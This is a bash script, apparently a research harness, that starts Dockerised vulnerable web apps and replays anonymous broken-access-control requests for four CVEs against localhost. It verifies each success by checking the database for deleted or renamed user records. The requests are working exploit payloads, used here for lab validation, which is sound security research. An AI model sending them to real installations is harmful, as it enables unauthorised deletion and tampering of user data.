#!/usr/bin/env bash

set -euo pipefail

PROJECT_ROOT="${PROJECT_ROOT:-/srv/bacfuzz/BACFuzz-Project}"
WUT_ROOT="$PROJECT_ROOT/.upstream/BACFuzz/WUT"
RUN_ROOT="${RUN_ROOT:-/srv/bacfuzz/runs}"
WAIT_ATTEMPTS="${WAIT_ATTEMPTS:-120}"

umask 0002
stamp="$(date -u +%Y%m%dT%H%M%SZ)"
run_dir="$RUN_ROOT/known-case-validation-$stamp"
mkdir -p "$run_dir"
printf '%s\n' "$run_dir" > "$RUN_ROOT/current-known-case-validation.txt"
exec > >(tee -a "$run_dir/validation.log") 2>&1

active_target=""
restored=0

status() {
  printf '%s\t%s\t%s\t%s\n' "$(date -u +%Y-%m-%dT%H:%M:%SZ)" "$1" "$2" "$3" \
    | tee -a "$run_dir/status.tsv"
}

stop_target() {
  local target="$1"
  [[ -d "$WUT_ROOT/$target" ]] || return 0
  (cd "$WUT_ROOT/$target" && sudo docker compose down --volumes) || true
}

wait_http() {
  local url="$1" code="" attempt
  for attempt in $(seq 1 "$WAIT_ATTEMPTS"); do
    code="$(curl -sS -o /dev/null -w '%{http_code}' --max-time 3 "$url" 2>/dev/null || true)"
    if [[ "$code" == 200 || "$code" == 301 || "$code" == 302 ]]; then
      printf '%s\n' "$code"
      return 0
    fi
    sleep 2
  done
  printf '%s\n' "${code:-000}"
  return 1
}

wait_db() {
  local target="$1" attempt
  for attempt in $(seq 1 "$WAIT_ATTEMPTS"); do
    if (cd "$WUT_ROOT/$target" && sudo docker compose exec -T db \
      mysql -uuser -ppassword db -Nse 'SELECT 1') >/dev/null 2>&1; then
      return 0
    fi
    sleep 2
  done
  return 1
}

start_clean_target() {
  local target="$1" readiness_url="$2" code
  [[ -n "$active_target" ]] && stop_target "$active_target"
  active_target="$target"
  status "$target" target reset_start
  stop_target "$target"
  (cd "$WUT_ROOT/$target" && sudo docker compose up --detach --force-recreate --no-build) \
    > "$run_dir/$target-target.log" 2>&1
  code="$(wait_http "$readiness_url")"
  wait_db "$target"
  status "$target" target "ready_http_$code"
}

db_query() {
  local target="$1" query="$2"
  (cd "$WUT_ROOT/$target" && sudo docker compose exec -T db \
    mysql -uuser -ppassword db -Nse "$query") 2>/dev/null
}

record_result() {
  local target="$1" endpoint="$2" actor="$3" before="$4" after="$5" http="$6" result="$7"
  printf '%s\t%s\t%s\t%s\t%s\t%s\t%s\n' \
    "$target" "$endpoint" "$actor" "$before" "$after" "$http" "$result" \
    >> "$run_dir/results.tsv"
  status "$target" validation "$result"
}

restore_primary() {
  local code
  [[ "$restored" == 1 ]] && return 0
  restored=1
  [[ -n "$active_target" ]] && stop_target "$active_target"
  active_target=""
  (cd "$WUT_ROOT/CVE_2025_0802" && sudo docker compose up --detach --force-recreate --no-build) \
    > "$run_dir/restore-primary.log" 2>&1
  code="$(wait_http http://localhost:8088/)"
  status CVE_2025_0802 restore "http_$code"
}

trap restore_primary EXIT
trap 'restore_primary; exit 130' INT TERM

printf 'target\tendpoint\tactor\tbefore\tafter\thttp\tresult\n' > "$run_dir/results.tsv"
status validation batch starting
stop_target CVE_2025_0802

start_clean_target CVE_2025_0843 http://localhost:8088/login.php
before="$(db_query CVE_2025_0843 'SELECT COUNT(*) FROM student WHERE id=29')"
http="$(curl -sS -o "$run_dir/CVE_2025_0843-response.txt" -w '%{http_code}' --max-time 10 \
  'http://localhost:8088/del.php?del=29')"
after="$(db_query CVE_2025_0843 'SELECT COUNT(*) FROM student WHERE id=29')"
result=failed
[[ "$before" == 1 && "$after" == 0 ]] && result=verified_before_after
record_result CVE_2025_0843 '/del.php?del=<student_id>' anonymous "$before" "$after" "$http" "$result"

start_clean_target CVE_2025_3537 http://localhost:8088/login.php
before="$(db_query CVE_2025_3537 'SELECT name FROM users WHERE user_id=4')"
http="$(curl -sS -o "$run_dir/CVE_2025_3537-response.txt" -w '%{http_code}' --max-time 10 \
  --data-urlencode 'user_id=4' \
  --data-urlencode 'inputName=bacfuzz_anon_replay' \
  --data-urlencode 'email=employee@local.co' \
  --data-urlencode 'password=' \
  --data-urlencode 'depart=Employee' \
  --data-urlencode 'role=employee' \
  'http://localhost:8088/admin/update-user.php')"
after="$(db_query CVE_2025_3537 'SELECT name FROM users WHERE user_id=4')"
result=failed
[[ "$before" != bacfuzz_anon_replay && "$after" == bacfuzz_anon_replay ]] && result=verified_before_after
record_result CVE_2025_3537 '/admin/update-user.php user_id=<user_id>' anonymous "$before" "$after" "$http" "$result"

start_clean_target CVE_2024_3139 http://localhost:8088/lms/
before="$(db_query CVE_2024_3139 'SELECT firstname FROM users WHERE id=6')"
http="$(curl -sS -o "$run_dir/CVE_2024_3139-response.txt" -w '%{http_code}' --max-time 10 \
  --data-urlencode 'id=6' \
  --data-urlencode 'firstname=bacfuzz_anon_replay' \
  'http://localhost:8088/lms/classes/Users.php?f=save')"
after="$(db_query CVE_2024_3139 'SELECT firstname FROM users WHERE id=6')"
result=failed
[[ "$before" != bacfuzz_anon_replay && "$after" == bacfuzz_anon_replay ]] && result=verified_before_after
record_result CVE_2024_3139 '/lms/classes/Users.php?f=save id=<id>' anonymous "$before" "$after" "$http" "$result"

start_clean_target CVE_2024_40480 http://localhost:8088/
before="$(db_query CVE_2024_40480 "SELECT COUNT(*) FROM user WHERE email='abc@gmail.com'")"
http="$(curl -sS -o "$run_dir/CVE_2024_40480-response.txt" -w '%{http_code}' --max-time 10 \
  'http://localhost:8088/admin/update.php?uemail=abc%40gmail.com')"
after="$(db_query CVE_2024_40480 "SELECT COUNT(*) FROM user WHERE email='abc@gmail.com'")"
result=failed
[[ "$before" == 1 && "$after" == 0 ]] && result=verified_before_after
record_result CVE_2024_40480 '/admin/update.php?uemail=<email>' anonymous "$before" "$after" "$http" "$result"

status validation batch complete
chmod -R g+rwX "$run_dir"
restore_primary
